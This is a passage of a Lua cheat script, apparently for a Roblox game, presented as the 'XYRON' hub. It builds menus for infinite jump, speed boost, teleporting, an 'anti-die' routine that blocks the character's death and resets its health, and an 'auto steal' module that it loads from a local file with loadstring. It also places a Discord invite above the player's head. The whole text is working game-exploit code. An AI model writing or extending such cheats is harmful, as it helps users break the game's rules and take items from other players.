	g.ResetOnSpawn = false
	g.IgnoreGuiInset = true
	g.DisplayOrder = 1003
	g.Parent = PlayerGui
	local b = Instance.new("TextButton")
	b.Size = UDim2.new(0, 110, 0, 36)
	b.Position = UDim2.new(0.5, -55, 0, 12)
	b.BackgroundColor3 = Color3.fromRGB(35, 35, 35)
	b.Text = "INF JUMP"
	b.TextColor3 = Color3.fromRGB(219, 219, 219)
	b.Font = Enum.Font.GothamBlack
	b.TextSize = 13
	b.Parent = g
	Instance.new("UICorner", b).CornerRadius = UDim.new(0, 10)
	local s = Instance.new("UIStroke", b)
	s.Color = Color3.fromRGB(183, 183, 183)
	s.Thickness = 1.5
	b.MouseButton1Click:Connect(tpToBestChilli)
	-- drag
	do
local dragging, dragStart, startPos, moved
b.InputBegan:Connect(function(input)
if St.guiLock then return end
if input.UserInputType == Enum.UserInputType.MouseButton1 or input.UserInputType == Enum.UserInputType.Touch then
dragging = true
moved = false
dragStart = input.Position
startPos = b.Position
input.Changed:Connect(function()
if input.UserInputState == Enum.UserInputState.End then dragging = false end
end)
end
end)
UIS.InputChanged:Connect(function(input)
if not dragging or St.guiLock then return end
if input.UserInputType == Enum.UserInputType.MouseMovement or input.UserInputType == Enum.UserInputType.Touch then
local d = input.Position - dragStart
if math.abs(d.X) > 4 or math.abs(d.Y) > 4 then moved = true end
if moved then
b.Position = UDim2.new(startPos.X.Scale, startPos.X.Offset + d.X, startPos.Y.Scale, startPos.Y.Offset + d.Y)
end
end
end)
	end
end)

-- TP Best keybind removed



----------------------------------------------------------------
-- OVERHEAD: real speed + discord (from XYRON)
----------------------------------------------------------------
local overheadGui, overheadSpeedLabel
function setupOverheadInfo(char)
	char = char or LP.Character
	if not char then return end
	local head = char:FindFirstChild("Head") or char:WaitForChild("Head", 5)
	if not head then
-- fallback HRP
head = char:FindFirstChild("HumanoidRootPart")
if not head then return end
	end
	pcall(function()
local old = head:FindFirstChild("XYRONOverheadInfo")
if old then old:Destroy() end
	end)
	if overheadGui then pcall(function() overheadGui:Destroy() end) end
	overheadGui = Instance.new("BillboardGui")
	overheadGui.Name = "XYRONOverheadInfo"
	overheadGui.Size = UDim2.new(0, 420, 0, 96)
	overheadGui.StudsOffset = Vector3.new(0, 2.8, 0)
	overheadGui.AlwaysOnTop = true
	overheadGui.MaxDistance = 200
	overheadGui.LightInfluence = 0
	overheadGui.Adornee = head
	overheadGui.Parent = head
	local titleLbl = Instance.new("TextLabel")
	titleLbl.Size = UDim2.new(1, 0, 0, 22)
	titleLbl.Position = UDim2.new(0, 0, 0, 0)
	titleLbl.BackgroundTransparency = 1
	titleLbl.Text = "discord.gg/KhaETjkxs"
	titleLbl.TextColor3 = Color3.fromRGB(219, 219, 219)
	titleLbl.TextStrokeColor3 = Color3.fromRGB(0, 0, 0)
	titleLbl.TextStrokeTransparency = 0
	-- Use a mixed-case font; Bangers renders text as uppercase.
	titleLbl.Font = Enum.Font.GothamBold
	titleLbl.TextSize = 17
	titleLbl.Parent = overheadGui
	local discordLbl = Instance.new("TextLabel")
	discordLbl.Size = UDim2.new(1, 0, 0, 20)
	discordLbl.Position = UDim2.new(0, 0, 0, 22)
	discordLbl.BackgroundTransparency = 1
	discordLbl.Text = ""
	discordLbl.TextColor3 = Color3.fromRGB(255, 255, 255)
	discordLbl.TextStrokeColor3 = Color3.fromRGB(0, 0, 0)
	discordLbl.TextStrokeTransparency = 0
	discordLbl.Font = Enum.Font.Bangers
	discordLbl.TextSize = 16
	discordLbl.Parent = overheadGui
	overheadSpeedLabel = Instance.new("TextLabel")
	overheadSpeedLabel.Size = UDim2.new(1, 0, 0, 22)
	overheadSpeedLabel.Position = UDim2.new(0, 0, 0, 44)
	overheadSpeedLabel.BackgroundTransparency = 1
	overheadSpeedLabel.Text = "Speed: 0.0"
	overheadSpeedLabel.TextColor3 = Color3.fromRGB(255, 255, 255)
	overheadSpeedLabel.TextStrokeColor3 = Color3.fromRGB(0, 0, 0)
	overheadSpeedLabel.TextStrokeTransparency = 0
	overheadSpeedLabel.Font = Enum.Font.Bangers
	overheadSpeedLabel.TextSize = 18
	overheadSpeedLabel.Parent = overheadGui
end
if not _G._RyxOverheadLoop then
	_G._RyxOverheadLoop = true
	LP.CharacterAdded:Connect(function(ch)
task.wait(0.5)
setupOverheadInfo(ch)
	end)
	if LP.Character then task.defer(function() setupOverheadInfo(LP.Character) end) end
	RS.RenderStepped:Connect(function()
if not overheadSpeedLabel then return end
local char = LP.Character
local root = char and char:FindFirstChild("HumanoidRootPart")
if not root then return end
local v = root.AssemblyLinearVelocity
local actual = Vector3.new(v.X, 0, v.Z).Magnitude
local target = 0
pcall(function() target = getActiveMoveSpeed() end)
if St.speedOn and target > 0 then
overheadSpeedLabel.Text = string.format("Speed: %.0f (%.0f)", target, actual)
else
overheadSpeedLabel.Text = string.format("Speed: %.1f", actual)
end
	end)
end


print("[XYRON] TP TO BEST (Chilli) ready | key B | nut TP BEST")



-- ============================================================
-- LOAD FULL RYX AUTO STEAL (V1 / Semi V1-V2 / V3)
-- ============================================================
_G.XYRONStealPause = (St.stealPause == true)
task.spawn(function()
	local src
	pcall(function()
if readfile and isfile and isfile("XYRON_Auto_Steal_Embedded.lua") then
src = readfile("XYRON_Auto_Steal_Embedded.lua")
end
	end)
	-- fallback: try workspace artifact path won't work in-game; embed minimal wire
	if not src then
-- Use already-defined setAutoSteal in this file; boost by calling Ryx setups if present
warn("[Ryx] AutoSteal embed not found via readfile — using internal + global hooks")
	else
local fn, err = loadstring(src)
if fn then
pcall(fn)
print("[Ryx] AutoSteal full loaded")
else
warn("[Ryx] AutoSteal load err", err)
end
	end
	-- Wire toggles to Ace sync
	local function syncSteal()
_G.XYRONStealPause = (St.stealPause == true)
autoStealEnabled = St.autoSteal == true
_G.autoStealEnabled = autoStealEnabled
if St.stealVer == "V1" then
selectedStealMode = "Normal"
elseif St.stealVer == "V2" then
selectedStealMode = "Semi"
autoStealV2Version = "V1"
elseif St.stealVer == "V3" then
selectedStealMode = "Semi"
autoStealV2Version = "V2"
end
autoStealRadius = tonumber(St.stealRadius) or 60
autoStealV1PausePercent = tonumber(St.stealPausePct) or 75
if _G.__AceSetupNormalAutoSteal then pcall(_G.__AceSetupNormalAutoSteal) end
if _G.__AceSetupSemiAutoSteal then pcall(_G.__AceSetupSemiAutoSteal) end
if autoStealEnabled then
if selectedStealMode == "Normal" or selectedStealMode == "V1" then
if _G.AceNormalAutoStealStart then pcall(_G.AceNormalAutoStealStart) end
else
if _G.AceSemiAutoStealStart then pcall(_G.AceSemiAutoStealStart) end
end
else
if _G.AceNormalAutoStealStop then pcall(_G.AceNormalAutoStealStop) end
if _G.AceSemiAutoStealStop then pcall(_G.AceSemiAutoStealStop) end
end
if _G.AceAutoStealSync then pcall(_G.AceAutoStealSync) end
	end
	_G.XYRONSyncAutoSteal = syncSteal
	-- override setAutoSteal (giữ bar + refresh nút mobile)
	local _oldSet = setAutoSteal
	setAutoSteal = function(on)
St.autoSteal = on and true or false
autoStealEnabled = St.autoSteal
if St.autoSteal then
if type(startAutoSteal) == "function" then pcall(startAutoSteal) end
else
if type(stopAutoSteal) == "function" then pcall(stopAutoSteal) end
end
syncSteal()
if _G.XYRONRefreshStealBtn then pcall(_G.XYRONRefreshStealBtn) end
if ToggleRefs and ToggleRefs.autoSteal and ToggleRefs.autoSteal.setVisual then
pcall(ToggleRefs.autoSteal.setVisual, St.autoSteal == true)
end
saveCfg()
	end
end)

-- Wallpaper list (XYRON style)
local RYX_WALLS = {
	-- Empire BG only
	"rbxassetid://126832513729779","rbxassetid://81347949983999","rbxassetid://76940707345653",
	"rbxassetid://100648743625857","rbxassetid://73857705647948","rbxassetid://86237559415852",
	"rbxassetid://81474116937197","rbxassetid://86668822094069","rbxassetid://108384375206363",
	"rbxassetid://86791880986403","rbxassetid://126414648469223",
}
St.wallIndex = math.clamp(tonumber(St.wallIndex) or 1, 1, math.max(1, #RYX_WALLS))
task.defer(function()
	if not pageSet then return end
	section(pageSet, "* — WALLPAPER", 25)
	local wr = row(pageSet, 40, 28)
	local img = Instance.new("ImageLabel")
	img.Size = UDim2.new(0, 56, 0, 32)
	img.Position = UDim2.new(0, 8, 0.5, -16)
	img.BackgroundColor3 = C.box
	img.ScaleType = Enum.ScaleType.Crop
	img.Image = RYX_WALLS[St.wallIndex] or RYX_WALLS[1]
	img.ZIndex = 2
	img.Parent = wr
	Instance.new("UICorner", img).CornerRadius = UDim.new(0, 6)
	local idxLbl = Instance.new("TextLabel")
	idxLbl.Size = UDim2.new(0, 48, 0, 20)
	idxLbl.Position = UDim2.new(0, 70, 0.5, -10)
	idxLbl.BackgroundTransparency = 1
	idxLbl.Text = "#" .. tostring(St.wallIndex) .. "/" .. tostring(#RYX_WALLS)
	idxLbl.TextColor3 = C.textDim
	idxLbl.Font = Enum.Font.GothamBold
	idxLbl.TextSize = 11
	idxLbl.ZIndex = 2
	idxLbl.Parent = wr
	local function applyWall()
local n = #RYX_WALLS
if n < 1 then return end
St.wallIndex = ((tonumber(St.wallIndex) or 1) - 1) % n + 1
local asset = RYX_WALLS[St.wallIndex]
img.Image = asset
idxLbl.Text = "#" .. tostring(St.wallIndex) .. "/" .. tostring(n)
local bg = Main:FindFirstChild("WallBG")
if not bg then
bg = Instance.new("ImageLabel")
bg.Name = "WallBG"
bg.Size = UDim2.new(1, 0, 1, 0)
bg.Position = UDim2.new(0, 0, 0, 0)
bg.BackgroundTransparency = 1
bg.ScaleType = Enum.ScaleType.Crop
bg.ZIndex = 0
bg.Active = false
bg.Selectable = false
bg.ZIndex = 0
bg.Parent = Main
-- dim overlay for deeper look while keeping UI clickable
local dim = Instance.new("Frame")
dim.Name = "WallDim"
dim.Size = UDim2.new(1, 0, 1, 0)
dim.BackgroundColor3 = Color3.new(0, 0, 0)
dim.BackgroundTransparency = 0.45
dim.BorderSizePixel = 0
dim.ZIndex = 0
dim.Active = false
dim.Selectable = false
dim.Parent = Main
Instance.new("UICorner", bg).CornerRadius = UDim.new(0, 12)
for _, ch in ipairs(Main:GetChildren()) do
if ch ~= bg and ch.Name ~= "WallDim" and ch:IsA("GuiObject") then
if ch.ZIndex < 2 then ch.ZIndex = 2 end
end
end
end
bg.Image = asset
bg.ImageTransparency = math.clamp(tonumber(St.wallOpacity) or 0.12, 0, 0.85)
bg.Active = false
bg.Selectable = false
bg.ScaleType = Enum.ScaleType.Crop
bg.Visible = true
Main.BackgroundTransparency = 0.55
saveCfg()
	end
	applyWall()
	for i, sign in ipairs({"-", "+"}) do
local b = Instance.new("TextButton")
b.Size = UDim2.new(0, 30, 0, 28)
b.Position = UDim2.new(1, -72 + (i-1)*34, 0.5, -14)
b.BackgroundColor3 = C.box
b.Text = sign
b.TextColor3 = C.text
b.Font = Enum.Font.GothamBold
b.TextSize = 16
b.AutoButtonColor = true
b.Active = true
b.ZIndex = 3
b.Parent = wr
Instance.new("UICorner", b).CornerRadius = UDim.new(0, 6)
local function step()
local n = #RYX_WALLS
if n < 1 then return end
St.wallIndex = (tonumber(St.wallIndex) or 1) + (sign == "+" and 1 or -1)
if St.wallIndex < 1 then St.wallIndex = n end
if St.wallIndex > n then St.wallIndex = 1 end
applyWall()
end
b.MouseButton1Click:Connect(step)
b.Activated:Connect(step)
	end
	-- V3 mode button in auto steal section
	if pagePlayer then
-- add V3 option note via reusing stealVer
	end
end)

-- Mini = circle combat when closed
task.defer(function()
	local miniGui = PlayerGui:FindFirstChild("XYRONHubFullMini")
	local mini = miniGui and miniGui:FindFirstChildWhichIsA("TextButton")
	if mini then
mini.Size = UDim2.new(0, 110, 0, 36)
mini.Text = "XYRON"
mini.TextSize = 22
local c0 = mini:FindFirstChildOfClass("UICorner")
if c0 then c0.CornerRadius = UDim.new(0, 8) end
	end
	-- Title bar rectangle text
	local mainGui = PlayerGui:FindFirstChild("XYRONHubFullMenu")
	local main = mainGui and mainGui:FindFirstChild("Main")
	if main then
local top = main:FindFirstChild("TopBar") or main:FindFirstChildWhichIsA("Frame")
if top then
for _, x in ipairs(top:GetDescendants()) do
if x:IsA("TextLabel") and (x.Text:find("RYX") or x.Text:find("Ryx")) then
x.Text = "XYRON ON TOP"
end
end
end
	end
end)

-- Watchdog: nếu toggle ON mà logic chết → ON lại
if not _G._RyxLogicWatchdog then
	_G._RyxLogicWatchdog = true
	task.spawn(function()
while true do
task.wait(8)
pcall(function()
if St.speedOn then
local alive = false
if speedConnection then pcall(function() alive = speedConnection.Connected == true end) end
if not alive and startSpeedBoost then
speedConnection = nil
startSpeedBoost()
end
end
if St.infJump and InfJumpState and not InfJumpState.enabled then
if startInfJump then startInfJump() end
end
if St.antiRagdoll and AntiRagdollV2 and not AntiRagdollV2.Enabled then
if startAntiRagdoll then startAntiRagdoll() end
end
if St.autoSteal and _G.XYRONSyncAutoSteal then
pcall(_G.XYRONSyncAutoSteal)
end
end)
end
	end)
end

print("[Free All Gear] Speed | InfJump Empire | RagdollTP | AutoSteal | Wallpaper | Control")


-- Auto-save ALL settings every 3s — mọi vị trí + trạng thái đóng/mở + sizes (không bỏ sót)
task.spawn(function()
	while task.wait(3) do
pcall(function()
-- Main menu
if Main and Main.Parent then
St._mainPos = {Main.Position.X.Scale, Main.Position.X.Offset, Main.Position.Y.Scale, Main.Position.Y.Offset}
St.menuOpen = Main.Visible == true
end
-- Mini open button
local miniGui = PlayerGui:FindFirstChild("XYRONHubFullMini")
local mini = miniGui and miniGui:FindFirstChildWhichIsA("TextButton")
if mini then
St._miniPos = {mini.Position.X.Scale, mini.Position.X.Offset, mini.Position.Y.Scale, mini.Position.Y.Offset}
end
-- Mode bar
local mb = PlayerGui:FindFirstChild("XYRONHubModeBar")
if mb then
local f = mb:FindFirstChildWhichIsA("Frame")
if f then
St._modeBarPos = {f.Position.X.Scale, f.Position.X.Offset, f.Position.Y.Scale, f.Position.Y.Offset}
end
end
-- Action + Mode buttons: lưu POSITION của Frame holder (A_* / M_*), không phải TextButton
St._btnPos = St._btnPos or {}
local function snapHolders(gui)
if not gui then return end
for _, holder in ipairs(gui:GetChildren()) do
if holder:IsA("Frame") or holder:IsA("TextButton") then
local key = holder.Name
if key and (key:sub(1,2) == "A_" or key:sub(1,2) == "M_") then
St._btnPos[key] = {
holder.Position.X.Scale, holder.Position.X.Offset,
holder.Position.Y.Scale, holder.Position.Y.Offset,
holder.Size.X.Offset, holder.Size.Y.Offset
}
end
end
end
end
snapHolders(PlayerGui:FindFirstChild("XYRONHubActionButtons"))
snapHolders(PlayerGui:FindFirstChild("XYRONHubModeBar"))
-- Panel TP
local tp = PlayerGui:FindFirstChild("XYRONHubbTP")
if tp then
local m = tp:FindFirstChild("TPMain")
if m then
St._tpMainPos = {m.Position.X.Scale, m.Position.X.Offset, m.Position.Y.Scale, m.Position.Y.Offset}
St._tpMinimized = (m.Size.Y.Offset or 0) < 120
end
end
-- Auto Steal floating GUI pos if any
local asg = PlayerGui:FindFirstChild("XYRONAutoStealGui")
if asg then
local mf = asg:FindFirstChildWhichIsA("Frame")
if mf then
St._stealGuiPos = {mf.Position.X.Scale, mf.Position.X.Offset, mf.Position.Y.Scale, mf.Position.Y.Offset}
end
end
saveCfg() -- dump toàn bộ St
end)
	end
end)

-- restore positions on load
task.defer(function()
	pcall(function()
if St._mainPos and Main then
Main.Position = UDim2.new(St._mainPos[1], St._mainPos[2], St._mainPos[3], St._mainPos[4])
end
local miniGui = PlayerGui:FindFirstChild("XYRONHubFullMini")
local mini = miniGui and miniGui:FindFirstChildWhichIsA("TextButton")
if mini and St._miniPos then
mini.Position = UDim2.new(St._miniPos[1], St._miniPos[2], St._miniPos[3], St._miniPos[4])
end
	end)
end)

task.defer(function()
	if St.menuOpen == false then
pcall(function()
Main.Visible = false
Mini.Visible = true
end)
	end
end)

task.defer(function()
	if not pageSet then return end
	section(pageSet, "* — SENTRY BUTTON SIZE", 28)
	local sr = row(pageSet, 36, 29)
	local lbl = Instance.new("TextLabel")
	lbl.Size = UDim2.new(0.5, 0, 1, 0)
	lbl.BackgroundTransparency = 1
	lbl.Text = "Sentry size"
	lbl.TextColor3 = C.text
	lbl.Font = Enum.Font.Gotham
	lbl.TextSize = 12
	lbl.TextXAlignment = Enum.TextXAlignment.Left
	lbl.Position = UDim2.new(0, 8, 0, 0)
	lbl.Parent = sr
	local val = Instance.new("TextLabel")
	val.Size = UDim2.new(0, 40, 1, 0)
	val.Position = UDim2.new(1, -110, 0, 0)
	val.BackgroundTransparency = 1
	val.Text = tostring(St.btnSizes.sentry or 50)
	val.TextColor3 = C.textDim
	val.Font = Enum.Font.GothamBold
	val.Parent = sr
	for i, sign in ipairs({"-", "+"}) do
local b = Instance.new("TextButton")
b.Size = UDim2.new(0, 28, 0, 28)
b.Position = UDim2.new(1, -70 + (i-1)*32, 0.5, -14)
b.BackgroundColor3 = C.box
b.Text = sign
b.TextColor3 = C.text
b.Font = Enum.Font.GothamBold
b.Parent = sr
Instance.new("UICorner", b).CornerRadius = UDim.new(0, 6)
b.MouseButton1Click:Connect(function()
local cur = tonumber(St.btnSizes.sentry) or 50
cur = math.clamp(cur + (sign == "+" and 5 or -5), 20, 200)
St.btnSizes.sentry = cur
val.Text = tostring(cur)
if _G.XYRONUpdateMobileVisuals then
pcall(_G.XYRONUpdateMobileVisuals)
elseif _G.XYRONApplyMobile then
pcall(_G.XYRONApplyMobile)
end
saveCfg()
end)
	end
end)


-- ============================================================
-- PANEL TP STANDALONE (compact + rainbow border + markers)
-- ============================================================
task.spawn(function()
	local SAVE_BASE, SAVE_PET = nil, nil
	local function toVec(t)
if typeof(t) == "Vector3" then return t end
if type(t) == "table" then
local x,y,z = tonumber(t[1]) or tonumber(t.X), tonumber(t[2]) or tonumber(t.Y), tonumber(t[3]) or tonumber(t.Z)
if x and y and z then return Vector3.new(x,y,z) end
end
return nil
	end
	-- No nhớ base/pet giữa session — chỉ panel position
	SAVE_BASE = nil
	SAVE_PET = nil
	St._saveBase = nil
	St._savePet = nil
	print("[TP] base/pet memory disabled (panel pos only)")
	local DELAY_BASE = tonumber(St._delayBase) or 0.15
	local DELAY_PET = tonumber(St._delayPet) or 0.15
	local KEYBIND_TP = Enum.KeyCode.X
	St._keyTP = "X"
	local IS_TPING, panelLocked, MINIMIZE = false, false, St._tpMinimized == true
	local MARK_BASE, MARK_PET = nil, nil

	local function Marker(pos, col)
local p = Instance.new("Part")
p.Name = "XYRONTP_Marker"
p.Shape = Enum.PartType.Cylinder
p.Size = Vector3.new(0.35, 4, 4)
p.CFrame = CFrame.new(pos + Vector3.new(0, 0.2, 0)) * CFrame.Angles(0, 0, math.rad(90))
p.Anchored = true
p.CanCollide = false
p.Material = Enum.Material.Neon
p.Color = col
p.Transparency = 0.15
p.Parent = workspace
-- ring spin light
local light = Instance.new("PointLight", p)
light.Color = col
light.Brightness = 2
light.Range = 10
return p
	end
	local function clearMark(m)
if m then pcall(function() m:Destroy() end) end
	end

	local function SmoothTP(hrp, pos)
if not hrp or not pos then return end
pcall(function()
hrp.AssemblyLinearVelocity = Vector3.zero
hrp.CFrame = CFrame.new(pos + Vector3.new(0, 3, 0))
end)
	end
	local _chilliAntiDieToken = 0
	local function enableChilliAntiDie(hum, char, duration)
	    if not hum or not char then return function() end end
	    _chilliAntiDieToken = _chilliAntiDieToken + 1
	    local myToken = _chilliAntiDieToken
	    local conns = {}
	
	    pcall(function()
	        hum:SetStateEnabled(Enum.HumanoidStateType.Dead, false)
	    end)
	
	    table.insert(conns, hum:GetPropertyChangedSignal("Health"):Connect(function()
	        if myToken ~= _chilliAntiDieToken then return end
	        if hum and hum.Parent and hum.Health < hum.MaxHealth then
	            pcall(function() hum.Health = hum.MaxHealth end)
	        end
	    end))
	
	    local function onDied()
	        if myToken ~= _chilliAntiDieToken then return end
	        task.defer(function()
	            if myToken ~= _chilliAntiDieToken then return end
	            if hum and hum.Parent then
	                pcall(function()
	                    hum.Health = hum.MaxHealth
	                    hum:ChangeState(Enum.HumanoidStateType.Running)
	                end)
	            end
	        end)
	    end
	    table.insert(conns, hum.Died:Connect(onDied))
	
	    pcall(function()
	        if char:GetAttribute("BreakJoints") ~= nil then
	            char:SetAttribute("BreakJoints", false)
	        end
	    end)
	
	    local function disable()
	        if myToken ~= _chilliAntiDieToken then return end
	        _chilliAntiDieToken = _chilliAntiDieToken + 1
	        for _, c in ipairs(conns) do pcall(function() c:Disconnect() end) end
	        pcall(function()
	            if hum and hum.Parent then
	                hum:SetStateEnabled(Enum.HumanoidStateType.Dead, true)
	            end
	        end)
	    end
	
	    if duration and duration > 0 then
	        task.delay(duration, disable)
	    end
	    return disable
	end
	
	local function getLandPos(targetPos, char, hrp, hum)
	    local landY = targetPos.Y
	    pcall(function()
	        local ignore = {char}
	        for _, p in ipairs(workspace:GetChildren()) do
	            if p.Name == "SavePoint" then table.insert(ignore, p) end
	        end
	        local rayParams = RaycastParams.new()
	        rayParams.FilterDescendantsInstances = ignore
	        rayParams.FilterType = Enum.RaycastFilterType.Exclude
	        local origin = Vector3.new(targetPos.X, math.max(targetPos.Y, 0) + 100, targetPos.Z)
	        local hit = workspace:Raycast(origin, Vector3.new(0, -400, 0), rayParams)
	        if hit then
	            local offset = (hum and hum.HipHeight or 2) + ((hrp and hrp.Size.Y or 2) / 2)
	            landY = hit.Position.Y + offset
	        end
	    end)
	    return Vector3.new(targetPos.X, landY, targetPos.Z)
	end
	
	
	local function ChilliDrop(hrp, targetPos, char)
   if not hrp or not targetPos then return end
   char = char or LP.Character
   if not char then return end
   local hum = char:FindFirstChildOfClass("Humanoid")
   if not hum or hum.Health <= 0 then return end

   enableChilliAntiDie(hum, char, 1.2)
   pcall(function() hum.Health = hum.MaxHealth end)

   EquipFly(char)
   task.wait(0.02)

   local function stopVel()
       pcall(function()
           hrp.AssemblyLinearVelocity = Vector3.zero
           hrp.AssemblyAngularVelocity = Vector3.zero
       end)
   end

   -- 1) NHẤC BỔNG NHANH (Ace drop ascend rút ngắn)
   local ASCEND_DUR = 0.08
   local ASCEND_SPD = 180
   local t0 = tick()
   while tick() - t0 < ASCEND_DUR do
       if not hrp or not hrp.Parent then return end
       pcall(function()
           local v = hrp.AssemblyLinearVelocity
           hrp.AssemblyLinearVelocity = Vector3.new(v.X, ASCEND_SPD, v.Z)
       end)
       RS.Heartbeat:Wait()
   end

   -- 2) BAY THẲNG QUA điểm save (CFrame 1 lần, cao vừa để drop nhanh)
   local airY = targetPos.Y + 16
   stopVel()
   pcall(function()
       hrp.CFrame = CFrame.new(targetPos.X, airY, targetPos.Z)
       hrp.AssemblyLinearVelocity = Vector3.new(0, -200, 0) -- bắt đầu đập ngay
   end)

   -- 3) DROP ĐẬP ĐẤT NGAY như Ace (raycast + snap, chờ tối đa rất ngắn)
   local landY = targetPos.Y
   pcall(function()
       local ignore = {char}
       for _, p in ipairs(workspace:GetChildren()) do
           if p.Name == "SavePoint" then table.insert(ignore, p) end
       end
       local rayParams = RaycastParams.new()
       rayParams.FilterDescendantsInstances = ignore
       rayParams.FilterType = Enum.RaycastFilterType.Exclude
       local origin = Vector3.new(targetPos.X, airY + 5, targetPos.Z)
       local hit = workspace:Raycast(origin, Vector3.new(0, -400, 0), rayParams)
       if hit then
           local offset = (hum.HipHeight or 2) + (hrp.Size.Y / 2)
           landY = hit.Position.Y + offset
       end
   end)
   local landPos = Vector3.new(targetPos.X, landY, targetPos.Z)

   -- Chỉ chờ 1–2 frame rơi rồi snap (nhanh như Ace drop)
   local fallT = tick()
   while tick() - fallT < 0.10 do
       if not hrp or not hrp.Parent then break end
       if hrp.Position.Y <= landY + 6 then break end
       pcall(function()
           hrp.AssemblyLinearVelocity = Vector3.new(0, -220, 0)
       end)
       RS.Heartbeat:Wait()
   end

   pcall(function()
       hrp.CFrame = CFrame.new(landPos)
       hrp.AssemblyLinearVelocity = Vector3.zero
       hrp.AssemblyAngularVelocity = Vector3.zero
   end)
   stopVel()

   pcall(function()
       hum.Sit = false
       hum.PlatformStand = false
       hum.AutoRotate = true
       hum.Health = hum.MaxHealth
       hum:ChangeState(Enum.HumanoidStateType.Running)
   end)
   pcall(function()
       local cam = workspace.CurrentCamera
       local h = LP.Character and LP.Character:FindFirstChildOfClass("Humanoid")
       if cam and h then cam.CameraSubject = h end
   end)
	end
	local function EquipFly(char)
char = char or LP.Character
local hum = char and char:FindFirstChildOfClass("Humanoid")
if not hum then return end
for _, n in ipairs({"Flying Carpet", "Carpet", "Witch's Broom", "Cloud"}) do
local t = char:FindFirstChild(n) or LP.Backpack:FindFirstChild(n)
if t and t:IsA("Tool") then pcall(function() hum:EquipTool(t) end) return end
end
	end

	-- restore markers
	if SAVE_BASE then MARK_BASE = Marker(SAVE_BASE, Color3.fromRGB(216, 216, 216)) end
	if SAVE_PET then MARK_PET = Marker(SAVE_PET, Color3.fromRGB(154, 154, 154)) end

	pcall(function()
local old = PlayerGui:FindFirstChild("XYRONHubbTP")
if old then old:Destroy() end
	end)
	local gui = Gui
	local Main = Instance.new("Frame")
	Main.Name = "XYRON_TP_COMPACT"
	Main.Size = UDim2.new(0, 180, 0, 224)
	Main.Position = UDim2.new(0.02, 0, 0.28, 0)
	if type(St._tpMainPos) == "table" then
Main.Position = UDim2.new(St._tpMainPos[1], St._tpMainPos[2], St._tpMainPos[3], St._tpMainPos[4])
	end
	Main.BackgroundColor3 = Color3.fromRGB(14, 14, 14)
	Main.BorderSizePixel = 0
	Main.Active = true
	Main.ClipsDescendants = true
	Main.Parent = gui
	Main.ZIndex = 5
	local tpShadow = Instance.new("Frame")
	tpShadow.Name = "XYRON_TP_Shadow"
	tpShadow.Size = Main.Size
	tpShadow.Position = UDim2.new(Main.Position.X.Scale, Main.Position.X.Offset + 5, Main.Position.Y.Scale, Main.Position.Y.Offset + 6)
	tpShadow.BackgroundColor3 = Color3.fromRGB(0, 0, 0)
	tpShadow.BackgroundTransparency = 0.42
	tpShadow.BorderSizePixel = 0
	tpShadow.ZIndex = 4
	tpShadow.Parent = gui
	Instance.new("UICorner", tpShadow).CornerRadius = UDim.new(0, 14)
	task.spawn(function()
		while Main and Main.Parent and tpShadow and tpShadow.Parent do
			tpShadow.Position = UDim2.new(Main.Position.X.Scale, Main.Position.X.Offset + 5, Main.Position.Y.Scale, Main.Position.Y.Offset + 6)
			tpShadow.Size = Main.Size
			task.wait(0.08)
		end
	end)
	local finalSize = Main.Size
	Main.Size = UDim2.new(0, 168, 0, 208)
	TS:Create(Main, TweenInfo.new(0.32, Enum.EasingStyle.Quint, Enum.EasingDirection.Out), {Size = finalSize}):Play()
	Instance.new("UICorner", Main).CornerRadius = UDim.new(0, 12)
	pcall(function() applyRyxLogoBg(Main, 0.45) end)

	-- Premium monochrome border with a soft breathing effect
	local stroke = Instance.new("UIStroke", Main)
	stroke.Thickness = 1.4
	stroke.Color = Color3.fromRGB(205, 205, 205)
	stroke.Transparency = 0.22
	stroke.ApplyStrokeMode = Enum.ApplyStrokeMode.Border
	task.spawn(function()
		while Main and Main.Parent do
			local tw = TS:Create(stroke, TweenInfo.new(1.25, Enum.EasingStyle.Sine, Enum.EasingDirection.InOut), {Transparency = 0.52})
			tw:Play()
			tw.Completed:Wait()
			if not (Main and Main.Parent) then break end
			local tw2 = TS:Create(stroke, TweenInfo.new(1.25, Enum.EasingStyle.Sine, Enum.EasingDirection.InOut), {Transparency = 0.18})
			tw2:Play()
			tw2.Completed:Wait()
		end
	end)

	-- header row
	local ROW = 25
	local PAD = 7
	local function y(i) return 6 + (i - 1) * (ROW + 4) end

	local LockBtn = Instance.new("TextButton", Main)
	LockBtn.ZIndex = 8
	LockBtn.Size = UDim2.new(0, 54, 0, 24)
	LockBtn.Position = UDim2.new(0, PAD, 0, y(1))
	LockBtn.BackgroundColor3 = Color3.fromRGB(33, 33, 33)
	LockBtn.Text = "UNLOCK"
	LockBtn.TextColor3 = Color3.new(1,1,1)
	LockBtn.Font = Enum.Font.GothamBold
	LockBtn.TextSize = 10
	Instance.new("UICorner", LockBtn).CornerRadius = UDim.new(0, 6)

	local title = Instance.new("TextLabel", Main)
	title.Size = UDim2.new(1, -100, 0, 24)
	title.Position = UDim2.new(0, 64, 0, y(1))
	title.BackgroundTransparency = 1
	title.Text = "XYRON • TELEPORT"
	title.TextColor3 = Color3.fromRGB(218, 218, 218)
	title.Font = Enum.Font.GothamBold
	title.TextSize = 11
	title.TextXAlignment = Enum.TextXAlignment.Left

	local CloseBtn = Instance.new("TextButton", Main)
	CloseBtn.Size = UDim2.new(0, 26, 0, 24)
	CloseBtn.Position = UDim2.new(1, -34, 0, y(1))
	CloseBtn.BackgroundColor3 = Color3.fromRGB(33, 33, 33)
	CloseBtn.Text = MINIMIZE and "+" or "−"
	CloseBtn.TextColor3 = Color3.new(1,1,1)
	CloseBtn.Font = Enum.Font.GothamBold
	CloseBtn.TextSize = 16
	Instance.new("UICorner", CloseBtn).CornerRadius = UDim.new(0, 6)

	local body = Instance.new("Frame", Main)
	body.Name = "Body"
	body.Size = UDim2.new(1, -14, 0, 154)
	body.Position = UDim2.new(0, PAD, 0, y(2))
	body.BackgroundTransparency = 1
	body.Visible = not MINIMIZE

	local function mkBtn(text, row, col)
local b = Instance.new("TextButton", body)
b.Size = UDim2.new(1, 0, 0, ROW)
b.Position = UDim2.new(0, 0, 0, (row - 1) * (ROW + 4))
b.BackgroundColor3 = col
b.Text = text
b.TextColor3 = Color3.new(1,1,1)
b.Font = Enum.Font.GothamBold
b.TextSize = 12
Instance.new("UICorner", b).CornerRadius = UDim.new(0, 8)
return b
	end
	local function mkLabel(text, row)
local l = Instance.new("TextLabel", body)
l.Size = UDim2.new(1, -64, 0, ROW)
l.Position = UDim2.new(0, 0, 0, (row - 1) * (ROW + 4))
